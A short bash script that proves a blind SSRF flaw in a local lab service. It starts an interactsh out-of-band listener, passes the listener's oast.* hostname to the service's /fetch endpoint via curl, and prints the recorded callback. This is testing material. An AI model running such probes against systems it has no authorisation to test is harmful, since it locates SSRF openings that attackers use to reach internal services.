#!/bin/bash
# Real blind-SSRF proof against the local lab: start an OOB listener, send its
# hostname to /fetch, wait for the callback, print what the listener recorded.
cd /tmp || exit 1
rm -f oob.json oob.log ssrf.out
interactsh-client -json -o /tmp/oob.json -n 1 >/tmp/oob.log 2>&1 &
PID=$!
U=""
for _ in $(seq 1 20); do
  U=$(grep -oE "[a-z0-9]{10,}\.oast\.(pro|fun|site|online|me|live)" /tmp/oob.log | head -1)
  [ -n "$U" ] && break
  sleep 1
done
echo "client_log:"; head -5 /tmp/oob.log
echo "URL=$U"
if [ -z "$U" ]; then kill "$PID" 2>/dev/null; exit 1; fi
curl -s -o /tmp/ssrf.out -w "fetch_code=%{http_code} fetch_size=%{size_download}\n" \
  "http://127.0.0.1:8080/fetch?url=http://$U/probe?x=1"
for _ in $(seq 1 20); do
  [ -s /tmp/oob.json ] && break
  sleep 1
done
echo "oob_json:"; head -c 900 /tmp/oob.json; echo
kill "$PID" 2>/dev/null
